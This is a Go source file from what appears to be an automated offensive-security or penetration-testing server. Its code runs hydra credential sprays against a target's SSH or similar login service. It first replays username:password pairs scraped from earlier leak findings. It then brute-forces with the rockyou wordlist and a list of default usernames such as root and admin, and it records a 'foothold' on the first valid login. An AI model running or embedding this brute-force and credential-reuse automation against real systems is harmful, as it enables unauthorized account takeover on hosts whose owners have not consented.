package server

import (
	"context"
	"encoding/json"
	"fmt"
	"log"
	"os"
	"path/filepath"
	"strings"
	"time"

	"forge/db"
)

// credentialSprayTimeout is the step timeout for the hydra rockyou spray: a long
// online spray is expected, so the ceiling is six hours.
const credentialSprayTimeout = 21600 * time.Second

// credentialFlowUsers is the built-in username list the credential spray tries.
// A config leak (task 4) prepends any username it recovers.
var credentialFlowUsers = []string{"root", "admin", "administrator", "user"}

// hasFlow reports whether a flow name is in the selected set.
func hasFlow(flows []string, name string) bool {
	for _, f := range flows {
		if f == name {
			return true
		}
	}
	return false
}

// recordFootholdFlow records one foothold_flow activity row so typedLadderComplete
// can see that a selected flow actually ran. status is executed or foothold.
func (s *Server) recordFootholdFlow(t *Task, flow, status string) {
	meta, _ := json.Marshal(map[string]any{"flow": flow, "status": status})
	s.engine.emitActivity(t, db.Activity{
		Worker: "planner", Kind: footholdFlowKind,
		Summary:  fmt.Sprintf("foothold flow %s %s", flow, status),
		Metadata: meta,
	})
}

// credentialFlowService picks the sprayable service and the open port the
// enumerate phase recorded for it, drawn from both the asset open-port list and
// the typed recon facts. When a host exposes more than one credential service
// the highest-priority one wins (see credentialServices). It returns false when
// no open port maps to a known credential service.
func credentialFlowService(facts []*db.Node, assets []*db.Asset) (credentialService, int, bool) {
	ports := footholdAssetPorts(assets)
	for _, p := range typedReconOpenPorts(facts, assets) {
		ports = append(ports, p.Port)
	}
	svc, ok := credentialServiceForPorts(ports)
	if !ok {
		return credentialService{}, 0, false
	}
	return svc, svc.Port, true
}

// writeCredentialUserList writes the username list into tempDir and returns its
// path: any usernames a config leak supplied first, then the built-in list,
// deduplicated. hydra needs a file, not an inline list.
func writeCredentialUserList(tempDir string, leaked [][2]string) (string, error) {
	seen := map[string]bool{}
	var users []string
	add := func(u string) {
		u = strings.TrimSpace(u)
		if u == "" || seen[u] {
			return
		}
		seen[u] = true
		users = append(users, u)
	}
	for _, p := range leaked {
		add(p[0])
	}
	for _, u := range credentialFlowUsers {
		add(u)
	}
	path := filepath.Join(tempDir, "users.txt")
	if err := os.WriteFile(path, []byte(strings.Join(users, "\n")+"\n"), 0o600); err != nil {
		return "", err
	}
	return path, nil
}

// gatherLeakedCredentials parses credential pairs out of the task's fact and
// finding payloads, so a config-flow leak (SNMP walk, exposed config) feeds the
// credential spray.
func gatherLeakedCredentials(facts []*db.Node, findings []*db.Node) [][2]string {
	var b strings.Builder
	for _, set := range [][]*db.Node{facts, findings} {
		for _, n := range set {
			if n != nil && len(n.Payload) > 0 {
				b.Write(n.Payload)
				b.WriteByte('\n')
			}
		}
	}
	return parseLeakedCredentials(b.String())
}

// writeCombos writes non-empty user:secret pairs to path, one per line, for a
// hydra -C spray. It returns false when no pair has both fields.
func writeCombos(path string, pairs [][2]string) (bool, error) {
	var b strings.Builder
	for _, p := range pairs {
		if p[0] == "" || p[1] == "" {
			continue
		}
		b.WriteString(p[0])
		b.WriteByte(':')
		b.WriteString(p[1])
		b.WriteByte('\n')
	}
	if b.Len() == 0 {
		return false, nil
	}
	return true, os.WriteFile(path, []byte(b.String()), 0o600)
}

// runCredentialFlow sprays hydra against an SSH target the enumerate phase
// recorded: first any exact user:pass pairs a config leak supplied, then the
// rockyou wordlist. It records a foothold fact on the first valid login and
// always records a foothold_flow activity row. It makes no model call: a model
// outage cannot stop or choose this spray. A missing wordlist is recorded as
// evidence and no process is started.
func (s *Server) runCredentialFlow(ctx context.Context, t *Task, goal string, facts []*db.Node, assets []*db.Asset, leaked [][2]string) ([]string, bool) {
	host := typedEnumHost(goal)
	svc, port, ok := credentialFlowService(facts, assets)
	if host == "" || !ok {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return []string{"credential flow executed proto=none no-target"}, false
	}
	proto := svc.Name
	tempDir, err := os.MkdirTemp("", "forge-cred-")
	if err != nil {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return []string{"credential flow temp dir error"}, false
	}
	defer os.RemoveAll(tempDir)

	var evidence []string

	// Leaked credentials first: try the exact pairs before the broad spray.
	if len(leaked) > 0 {
		comboFile := filepath.Join(tempDir, "combos.txt")
		if ok, werr := writeCombos(comboFile, leaked); werr == nil && ok {
			if cargs, cerr := buildHydraServiceComboArgs(svc, host, port, comboFile); cerr == nil {
				cctx, cancel := context.WithTimeout(ctx, credentialSprayTimeout)
				out, _ := runExternal(cctx, "hydra", cargs)
				cancel()
				if creds := parseHydraCredentials(out); len(creds) > 0 {
					if rerr := recordFootholdFact(t.Store, footholdKindCredential, proto, creds[0].User); rerr != nil {
						log.Printf("[foothold] record credential fact: %v", rerr)
					}
					s.recordFootholdFlow(t, flowCredential, "foothold")
					return append(evidence, EvidenceExploitationSucceeded, "credential flow foothold proto="+proto+" source=config-leak"), true
				}
				evidence = append(evidence, "credential flow leaked-pairs no-foothold")
			}
		}
	}

	pass, err := rockyouPath(tempDir)
	if err != nil {
		// Error text contains wordlist-missing; do not exec hydra.
		s.recordFootholdFlow(t, flowCredential, "executed")
		return append(evidence, "credential flow "+err.Error()), false
	}
	users, err := writeCredentialUserList(tempDir, leaked)
	if err != nil {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return append(evidence, "credential flow userlist error"), false
	}
	args, err := buildHydraServiceArgs(svc, host, port, users, pass, sshBruteMaxThreads)
	if err != nil {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return append(evidence, "credential flow "+err.Error()), false
	}

	cctx, cancel := context.WithTimeout(ctx, credentialSprayTimeout)
	defer cancel()
	out, _ := runExternal(cctx, "hydra", args)
	if creds := parseHydraCredentials(out); len(creds) > 0 {
		if rerr := recordFootholdFact(t.Store, footholdKindCredential, proto, creds[0].User); rerr != nil {
			log.Printf("[foothold] record credential fact: %v", rerr)
		}
		s.recordFootholdFlow(t, flowCredential, "foothold")
		return append(evidence, EvidenceExploitationSucceeded, "credential flow foothold proto="+proto), true
	}
	s.recordFootholdFlow(t, flowCredential, "executed")
	return append(evidence, "credential flow executed proto="+proto+" foothold=absent"), false
}
